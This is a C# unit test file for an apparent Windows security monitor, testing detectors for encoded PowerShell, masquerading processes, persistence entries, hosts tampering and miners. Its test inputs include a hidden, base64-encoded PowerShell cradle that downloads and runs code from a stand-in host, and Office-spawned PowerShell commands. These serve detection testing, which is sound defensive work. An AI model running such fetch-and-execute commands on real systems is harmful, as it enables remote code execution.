using System.Text;
using Opticloud.Core.Data;
using Opticloud.Security;
using Opticloud.Security.Collectors;
using Opticloud.Security.Detectors;
using Opticloud.Security.Native;

namespace Opticloud.Tests;

public class SecurityTests
{
    // ---------- Ayudas: todo simulado, nada toca el sistema ----------

    private sealed class FakeCollector(string kind) : IPersistenceCollector
    {
        public List<PersistenceItem> Items { get; } = [];
        public string Kind => kind;
        public string Label => "falso " + kind;
        public IReadOnlyList<PersistenceItem> Collect(List<string> errors) => Items.ToList();
    }

    private static Func<string, SignatureInfo> FakeVerify(Dictionary<string, SignatureInfo> map) =>
        p => map.TryGetValue(p, out var s) ? s : new SignatureInfo(SignatureStatus.Unsigned, null, false, 0x800B0100);

    private static readonly SignatureInfo MsSigned = new(SignatureStatus.Valid, "Microsoft Windows", true, 0);
    private static readonly SignatureInfo DiscordSigned = new(SignatureStatus.Valid, "Discord Inc.", false, 0);

    private static ProcInfo P(int pid, int ppid, string name, string? path, string? cmd = null, int createdMin = 0) =>
        new(pid, ppid, name, path, cmd, new DateTime(2026, 11, 28, 10, 0, 0, DateTimeKind.Utc).AddMinutes(createdMin), TimeSpan.Zero, path != null);

    private static string Enc(string ps) => Convert.ToBase64String(Encoding.Unicode.GetBytes(ps));

    // ---------- Líneas de comando ----------

    [Fact]
    public void PowerShell_codificado_se_detecta_y_se_decodifica()
    {
        var f = CommandLineRules.Analyze($"powershell.exe -NoP -W Hidden -enc {Enc("IEX (New-Object Net.WebClient).DownloadString('http://ejemplo.invalid/x')")}");
        Assert.Contains(f, x => x.Kind == "encoded" && x.Severe && x.Explanation.Contains("DownloadString"));
        Assert.Contains(f, x => x.Kind == "hidden" && x.Mitre.Id == "T1564.003");
        Assert.Contains(f, x => x.Kind == "cradle");
    }

    [Fact]
    public void PowerShell_normal_de_herramientas_no_genera_ruido()
    {
        Assert.Empty(CommandLineRules.Analyze(@"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Users\x\.vscode\ext\start.ps1"));
        Assert.Empty(CommandLineRules.Analyze(@"""C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe"" -NoLogo"));
    }

    // ---------- Procesos ----------

    [Fact]
    public void Detecta_svchost_fuera_de_system32_aunque_el_firmante_sea_de_confianza()
    {
        var evil = @"C:\Users\x\AppData\Roaming\svchost.exe";
        var trust = new TrustList(TrustList.Defaults());
        var pa = new ProcessAnalyzer(new LocationClassifier(@"C:\Users\x"), FakeVerify(new() { [evil] = MsSigned }), trust);
        var procs = new List<ProcInfo> { P(100, 4, "svchost.exe", evil) };
        var a = pa.Evaluate(procs, procs, out _);
        var m = Assert.Single(a, x => x.DetectorId == "proc.masquerade");
        Assert.Equal(AlertLevel.Urgente, m.Level);
        Assert.Equal("T1036.005", m.Mitre!.Id);
    }

    [Fact]
    public void Documento_que_lanza_powershell_es_urgente_y_mensajeria_nativa_no()
    {
        var pa = new ProcessAnalyzer(new LocationClassifier(@"C:\Users\x"), FakeVerify([]), new TrustList([]));
        var procs = new List<ProcInfo>
        {
            P(10, 1, "WINWORD.EXE", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", createdMin: 0),
            P(11, 10, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -c whoami", createdMin: 1),
            P(20, 1, "brave.exe", @"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe", createdMin: 0),
            P(21, 20, "cmd.exe", @"C:\Windows\System32\cmd.exe", @"C:\WINDOWS\system32\cmd.exe /d /c ""C:\x\host.exe"" chrome-extension://abc/ --parent-window=0", createdMin: 2),
        };
        var a = pa.Evaluate(procs, procs, out _);
        var pc = Assert.Single(a, x => x.DetectorId == "proc.parent-child");
        Assert.Contains("WINWORD.EXE lanzó powershell.exe", pc.Title);
        Assert.Equal("T1204.002", pc.Mitre!.Id);
    }

    [Fact]
    public void Es_mio_sobre_powershell_silencia_el_mismo_origen_aunque_cambie_el_pid()
    {
        var claude = @"C:\Users\x\AppData\Local\claude\claude.exe";
        var cmd = @"C:\Windows\System32\cmd.exe";
        var ps = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        List<ProcInfo> Chain(int basePid) =>
        [
            P(100, 1, "claude.exe", claude, createdMin: 0),
            P(basePid, 100, "cmd.exe", cmd, "cmd /c powershell ...", createdMin: 1),
            P(basePid + 1, basePid, "powershell.exe", ps, "powershell -NoProfile -Command \"Invoke-Expression -Command $x\"", createdMin: 2),
        ];
        var first = new ProcessAnalyzer(new LocationClassifier(@"C:\Users\x"), FakeVerify([]), new TrustList([])).Evaluate(Chain(200), Chain(200), out _)
            .Single(a => a.DetectorId == "proc.powershell" && a.Where == ps);
        var trust = new TrustList([new TrustEntry("dedup", first.DedupKey, TrustScope.Todo, "Es mío")]);
        var later = new ProcessAnalyzer(new LocationClassifier(@"C:\Users\x"), FakeVerify([]), trust).Evaluate(Chain(900), Chain(900), out _);
        Assert.DoesNotContain(later, a => a.DetectorId == "proc.powershell" && a.Where == ps); // otro PID, mismo origen: silenciado

        // Pero el mismo comando lanzado desde Word NO queda silenciado.
        var word = new List<ProcInfo>
        {
            P(300, 1, "WINWORD.EXE", @"C:\Program Files\Office\WINWORD.EXE", createdMin: 0),
            P(301, 300, "powershell.exe", ps, "powershell -NoProfile -Command \"Invoke-Expression -Command $x\"", createdMin: 1),
        };
        Assert.Contains(new ProcessAnalyzer(new LocationClassifier(@"C:\Users\x"), FakeVerify([]), trust).Evaluate(word, word, out _), a => a.DetectorId == "proc.powershell");
    }

    [Fact]
    public void Pid_reutilizado_no_cuenta_como_padre()
    {
        var pa = new ProcessAnalyzer(new LocationClassifier(@"C:\Users\x"), FakeVerify([]), new TrustList([]));
        var procs = new List<ProcInfo>
        {
            P(10, 1, "excel.exe", @"C:\Program Files\Office\excel.exe", createdMin: 30), // nació DESPUÉS que el "hijo"
            P(11, 10, "cmd.exe", @"C:\Windows\System32\cmd.exe", "cmd /c dir", createdMin: 5),
        };
        Assert.DoesNotContain(pa.Evaluate(procs, procs, out _), x => x.DetectorId == "proc.parent-child");
    }

    [Fact]
    public void Sin_firma_en_descargas_avisa_y_la_lista_de_confianza_lo_silencia()
    {
        var vst = @"C:\Users\x\Downloads\plugin-gratis\herramienta.exe";
        var discord = @"C:\Users\x\AppData\Local\Discord\app-1.0\Discord.exe";
        var verify = FakeVerify(new() { [discord] = DiscordSigned });
        var procs = new List<ProcInfo> { P(50, 1, "herramienta.exe", vst), P(51, 1, "Discord.exe", discord) };
        using var sb = new Sandbox("sec-trust");
        File.WriteAllText(sb.P("dummy"), ""); // el analizador mira File.Exists: usamos rutas del sandbox
        var real = sb.File("Downloads/plugin-gratis/herramienta.exe");
        var realDiscord = sb.File("AppData/Local/Discord/app-1.0/Discord.exe");
        var loc = new LocationClassifier(sb.Root);
        procs = [P(50, 1, "herramienta.exe", real), P(51, 1, "Discord.exe", realDiscord)];
        verify = FakeVerify(new() { [realDiscord] = DiscordSigned });

        var a = new ProcessAnalyzer(loc, verify, new TrustList(TrustList.Defaults())).Evaluate(procs, procs, out _);
        var u = Assert.Single(a);
        Assert.Equal("proc.unsigned-writable", u.DetectorId);
        Assert.Equal(AlertLevel.Revisar, u.Level);

        var trusted = new TrustList(TrustList.Defaults().Append(new TrustEntry("path", real, TrustScope.Ubicacion, "mi plugin")));
        Assert.Empty(new ProcessAnalyzer(loc, verify, trusted).Evaluate(procs, procs, out _));
    }

    [Fact]
    public void Carpeta_en_raiz_de_c_escribible_cuenta_como_ubicacion_de_riesgo()
    {
        // Hallazgo de la prueba en vivo: C:\Centinela\_sandbox salía como "desconocida" y la alerta bajaba a Revisar.
        using var sb = new Sandbox("sec-acl");
        var exe = sb.File("falso-updater.exe", 4096);
        var loc = new LocationClassifier();
        Assert.Equal(LocationClass.CarpetaEscribible, loc.Classify(exe));
        Assert.True(LocationClassifier.IsUserWritable(loc.Classify(exe)));
        Assert.Equal(LocationClass.Sistema, loc.Classify(@"C:\Windows\System32\svchost.exe"));
        Assert.False(loc.IsWritableByUsers(@"C:\Windows\System32"));
        Assert.False(loc.IsWritableByUsers(@"C:\Program Files"));
    }

    [Fact]
    public void Entrada_run_nueva_sin_firma_en_carpeta_escribible_de_c_es_urgente()
    {
        using var sb = new Sandbox("sec-run-c");
        var exe = sb.File("prueba-run/falso-updater.exe", 4096);
        using var db = new OpticloudDb(sb.P("data/c.db"));
        var run = new FakeCollector("run");
        var engine = new SecurityEngine(db, [run], FakeVerify([]), new LocationClassifier());
        engine.RunFullReview(false, false, false);
        run.Items.Add(new PersistenceItem("run", @"HKCU\Run\OpticloudPrueba", $"\"{exe}\" --silencioso", exe, "OpticloudPrueba"));
        var a = Assert.Single(engine.RunFullReview(false, false, false).Alerts);
        Assert.Equal(AlertLevel.Urgente, a.Level);
        Assert.Contains("cualquier usuario puede modificar", a.WhyOdd);
    }

    [Fact]
    public void Typosquat_de_nombre_del_sistema()
    {
        Assert.True(ProcessAnalyzer.LooksLikeTyposquat("svch0st.exe", out var real));
        Assert.Equal("svchost.exe", real);
        Assert.False(ProcessAnalyzer.LooksLikeTyposquat("reaper.exe", out _));
    }

    // ---------- Persistencia y línea base ----------

    [Fact]
    public void Linea_base_primera_vez_no_alerta_y_despues_detecta_cambios()
    {
        using var sb = new Sandbox("sec-baseline");
        var evil = sb.File("AppData/Roaming/updater/upd.exe");
        var steam = sb.File("ProgramFiles/Steam/steam.exe");
        var rundll = @"C:\Windows\System32\rundll32.exe";
        using var db = new OpticloudDb(sb.P("data/c.db"));
        var run = new FakeCollector("run");
        run.Items.Add(new PersistenceItem("run", @"HKCU\Run\Steam", $"\"{steam}\" -silent", steam, "Steam"));
        var verify = FakeVerify(new() { [steam] = new SignatureInfo(SignatureStatus.Valid, "Valve", false, 0), [rundll] = MsSigned });
        var engine = new SecurityEngine(db, [run], verify, new LocationClassifier(sb.Root));

        var r1 = engine.RunFullReview(false, false, false);
        Assert.Empty(r1.Alerts);
        Assert.Contains(r1.Covered, c => c.Contains("línea base creada"));

        // Simulación: aparecen dos entradas nuevas y Steam cambia de argumentos.
        run.Items.Add(new PersistenceItem("run", @"HKCU\Run\Updater", $"\"{evil}\"", evil, "Updater"));
        run.Items.Add(new PersistenceItem("run", @"HKCU\Run\Helper", $"rundll32.exe C:\\Users\\x\\AppData\\a.dll,Start", rundll, "Helper"));
        run.Items[0] = run.Items[0] with { Value = $"\"{steam}\" -silent -nofriendsui" };
        var r2 = engine.RunFullReview(false, false, false);

        var upd = Assert.Single(r2.Alerts, a => a.Where.EndsWith("Updater"));
        Assert.Equal(AlertLevel.Urgente, upd.Level);           // sin firma + AppData
        Assert.Equal("T1547.001", upd.Mitre!.Id);
        var helper = Assert.Single(r2.Alerts, a => a.Where.EndsWith("Helper"));
        Assert.Contains("rundll32.exe", helper.WhyOdd);         // LOLBin firmado por Microsoft: NO se silencia
        Assert.DoesNotContain(r2.Alerts, a => a.Where.EndsWith("Steam") && a.Level > AlertLevel.Info); // Valve es de confianza

        // Se quita la entrada: aviso Info. Tercera revisión sin cambios: nada.
        run.Items.RemoveAll(i => i.Key.EndsWith("Updater"));
        var r3 = engine.RunFullReview(false, false, false);
        Assert.Contains(r3.Alerts, a => a.Level == AlertLevel.Info && a.Title.Contains("Updater"));
        Assert.Empty(engine.RunFullReview(false, false, false).Alerts);
    }

    [Fact]
    public void Linea_base_respeta_la_lista_de_confianza()
    {
        // Hallazgo de la instalación real: la primera revisión alertaba sobre la propia tarea de Opticloud.
        using var sb = new Sandbox("sec-baseline-trust");
        var mine = sb.File("Programs/MiApp/app.exe", 4096);
        var other = sb.File("Programs/Otro/raro.exe", 4096);
        using var db = new OpticloudDb(sb.P("data/c.db"));
        new SecurityStore(db).AddTrust(new TrustEntry("path", sb.P("Programs/MiApp") + "\\", TrustScope.Firma, "prueba"));
        var tasks = new FakeCollector("task");
        tasks.Items.Add(new PersistenceItem("task", @"\MiApp", $"\"{mine}\"", mine, @"\MiApp"));
        tasks.Items.Add(new PersistenceItem("task", @"\Raro", $"\"{other}\"", other, @"\Raro"));
        var engine = new SecurityEngine(db, [tasks], FakeVerify([]), new LocationClassifier(sb.Root));
        var a = Assert.Single(engine.RunFullReview(false, false, false).Alerts);
        Assert.Equal(@"\Raro", a.Where);
    }

    [Fact]
    public void Wmi_nuevo_es_urgente_siempre()
    {
        using var sb = new Sandbox("sec-wmi");
        using var db = new OpticloudDb(sb.P("data/c.db"));
        var wmi = new FakeCollector("wmi");
        var engine = new SecurityEngine(db, [wmi], FakeVerify([]));
        engine.RunFullReview(false, false, false);
        wmi.Items.Add(new PersistenceItem("wmi", "CommandLineEventConsumer.Name=\"x\"", "powershell -enc AAAA", null, "consumer x"));
        var a = Assert.Single(engine.RunFullReview(false, false, false).Alerts);
        Assert.Equal(AlertLevel.Urgente, a.Level);
        Assert.Equal("T1546.003", a.Mitre!.Id);
    }

    [Fact]
    public void Alertas_se_deduplican_en_el_almacen()
    {
        using var sb = new Sandbox("sec-dedup");
        using var db = new OpticloudDb(sb.P("data/c.db"));
        var store = new SecurityStore(db);
        var a = new Alert("x", AlertLevel.Revisar, "t", "w", "d", "y", FalsePositive.Media, "r", null, "tech", "k1");
        Assert.True(store.SaveAlert(a, TimeSpan.FromHours(24)));
        Assert.False(store.SaveAlert(a with { }, TimeSpan.FromHours(24)));
        Assert.Equal(1, store.AlertCount());
    }

    [Fact]
    public void Hosts_que_redirige_o_bloquea_sitios_de_seguridad()
    {
        var lines = new[] { "127.0.0.1 localhost", "203.0.113.7 www.pichincha.com", "0.0.0.0 update.microsoft.com", "0.0.0.0 ads.ejemplo.com" };
        var s = NetConfigCollector.SuspiciousHosts(lines).ToList();
        Assert.Equal(2, s.Count);
        Assert.Contains(s, x => x.Line.Contains("pichincha") && !x.BlocksSecurity);
        Assert.Contains(s, x => x.Line.Contains("update.microsoft.com") && x.BlocksSecurity);
    }

    [Fact]
    public void Servicios_por_usuario_con_sufijo_no_entran_en_la_linea_base()
    {
        // Hallazgo tras reiniciar: AarSvc_9e173 → AarSvc_a203a generaba 26 alertas falsas.
        var items = new ServicesCollector(false).Collect([]);
        Assert.DoesNotContain(items, i => System.Text.RegularExpressions.Regex.IsMatch(i.Key, @"^(AarSvc|CDPUserSvc|OneSyncSvc)_[0-9a-f]{4,6}$"));
        Assert.Contains(items, i => i.Key.Equals("CDPUserSvc", StringComparison.OrdinalIgnoreCase)); // la plantilla sí
    }

    [Fact]
    public void Hosts_real_se_lee_sin_errores()
    {
        var errors = new List<string>();
        var items = new NetConfigCollector().Collect(errors);
        Assert.Contains(items, i => i.Key == "hosts");
        Assert.DoesNotContain(errors, e => e.StartsWith("hosts"));
    }

    // ---------- Minero ----------

    [Fact]
    public void Minero_solo_si_estoy_inactivo_y_el_uso_se_sostiene()
    {
        var det = new ResourceAbuseDetector(new TrustList(TrustList.Defaults()));
        var t0 = new DateTime(2026, 11, 28, 3, 0, 0, DateTimeKind.Utc);
        var miner = new ResourceSample(77, "xmr.exe", @"C:\Users\x\AppData\Local\Temp\xmr.exe", 5, 95, null, false);
        var busy = TimeSpan.FromMinutes(1);
        var idle = TimeSpan.FromMinutes(15);

        Assert.Empty(det.Feed(t0, busy, [miner]));                       // estoy usando la PC
        Assert.Empty(det.Feed(t0, idle, [miner]));                       // empieza a contar
        Assert.Empty(det.Feed(t0.AddMinutes(3), idle, [miner]));         // aún no sostenido
        var a = Assert.Single(det.Feed(t0.AddMinutes(6), idle, [miner]));
        Assert.Equal(AlertLevel.Urgente, a.Level);                       // sin firma
        Assert.Equal("T1496.001", a.Mitre!.Id);
        Assert.Empty(det.Feed(t0.AddMinutes(7), idle, [miner]));         // una vez por hora
    }

    [Fact]
    public void Wallpaper_engine_usando_gpu_no_es_minero()
    {
        var det = new ResourceAbuseDetector(new TrustList(TrustList.Defaults()), sustain: TimeSpan.FromMinutes(1));
        var t0 = DateTime.UtcNow;
        var wp = new ResourceSample(9, "wallpaper64.exe", @"C:\Program Files (x86)\Steam\steamapps\common\wallpaper_engine\wallpaper64.exe", 2, 60, null, false);
        det.Feed(t0, TimeSpan.FromMinutes(20), [wp]).ToList();
        Assert.Empty(det.Feed(t0.AddMinutes(2), TimeSpan.FromMinutes(22), [wp]));
    }

    // ---------- Defender y notificaciones ----------

    [Fact]
    public void Defender_apagado_es_urgente_con_t1685()
    {
        var off = new DefenderStatus(true, true, false, true, true, false, 0, DateTime.UtcNow, null, null, "Normal", null);
        var a = DefenderAnalyzer.Evaluate(off, new BaselineDiff([], [], [], true), []);
        var rt = Assert.Single(a, x => x.DedupKey == "def.realtime-off");
        Assert.Equal(AlertLevel.Urgente, rt.Level);
        Assert.Equal("T1685", rt.Mitre!.Id);
        Assert.Contains(a, x => x.DedupKey == "def.tamper-off");
    }

    [Fact]
    public void Notificaciones_urgentes_al_momento_y_revisar_agrupadas()
    {
        var pol = new NotificationPolicy(TimeSpan.FromMinutes(15));
        var t = DateTime.UtcNow;
        Alert A(AlertLevel l, string k) => new("x", l, "título " + k, "w", "d", "y", FalsePositive.Media, "r", null, "t", k);

        var first = pol.Decide([A(AlertLevel.Revisar, "1"), A(AlertLevel.Revisar, "2"), A(AlertLevel.Info, "i")], t, quietMode: false);
        Assert.Single(first);
        Assert.Contains("2 cosas", first[0].Title);

        Assert.Empty(pol.Decide([A(AlertLevel.Revisar, "3")], t.AddMinutes(5), false));      // dentro de los 15 min
        Assert.Single(pol.Decide([A(AlertLevel.Urgente, "u")], t.AddMinutes(6), false));       // urgente sale igual
        Assert.DoesNotContain(pol.Decide([], t.AddMinutes(20), quietMode: true), x => x.Level == AlertLevel.Revisar); // silencio
        Assert.Single(pol.Decide([], t.AddMinutes(21), false));                                  // sale lo acumulado
    }

    // ---------- Pruebas contra Windows real (solo lectura / archivos del sandbox) ----------

    [Fact]
    public void Firma_por_catalogo_de_windows_se_reconoce()
    {
        var s = Authenticode.Verify(@"C:\Windows\System32\svchost.exe");
        Assert.Equal(SignatureStatus.Valid, s.Status);
        Assert.Contains("Microsoft", s.Signer);
    }

    [Fact]
    public void Archivo_firmado_y_alterado_da_firma_invalida()
    {
        var src = @"C:\Program Files\Git\cmd\git.exe";
        if (!File.Exists(src)) return; // no aplica sin Git
        Assert.Equal(SignatureStatus.Valid, Authenticode.Verify(src).Status);
        using var sb = new Sandbox("sec-sig");
        var copy = sb.P("git-alterado.exe");
        File.Copy(src, copy);
        using (var fs = new FileStream(copy, FileMode.Open, FileAccess.ReadWrite))
        {
            fs.Seek(0x400, SeekOrigin.Begin); // en el código, lejos de la firma
            var b = fs.ReadByte();
            fs.Seek(0x400, SeekOrigin.Begin);
            fs.WriteByte((byte)(b ^ 0xFF));
        }
        Assert.Equal(SignatureStatus.Invalid, Authenticode.Verify(copy).Status);
        Assert.Equal(SignatureStatus.Unsigned, Authenticode.Verify(sb.File("sin-firma.exe", 4096)).Status);
    }

    [Fact]
    public void Foto_de_procesos_incluye_el_proceso_actual_con_ruta_y_comando()
    {
        var me = Environment.ProcessId;
        var p = Assert.Single(ProcessSnapshot.Take(), x => x.Pid == me);
        Assert.True(p.Accessible);
        Assert.NotNull(p.Path);
        Assert.False(string.IsNullOrEmpty(p.CommandLine));
    }

    [Fact]
    public void Tabla_de_conexiones_se_lee()
    {
        Assert.Contains(ConnectionTable.Take(), c => c.State == TcpState.Listen);
    }

    [Fact]
    public void Analizar_con_defender_un_archivo_del_sandbox()
    {
        using var sb = new Sandbox("sec-defender");
        var f = sb.Text("inofensivo.txt", "Archivo de prueba de Opticloud.");
        var psi = DefenderMonitor.BuildScan(f, DefenderMonitor.FindMpCmdRun() ?? "MpCmdRun.exe");
        Assert.Equal(["-Scan", "-ScanType", "3", "-File", f, "-DisableRemediation"], psi.ArgumentList.ToList()); // ruta como argumento aparte
        var (code, output) = DefenderMonitor.Scan(f, TimeSpan.FromMinutes(2));
        Assert.True(code == 0, $"MpCmdRun salió con {code}: {output}");
    }
}
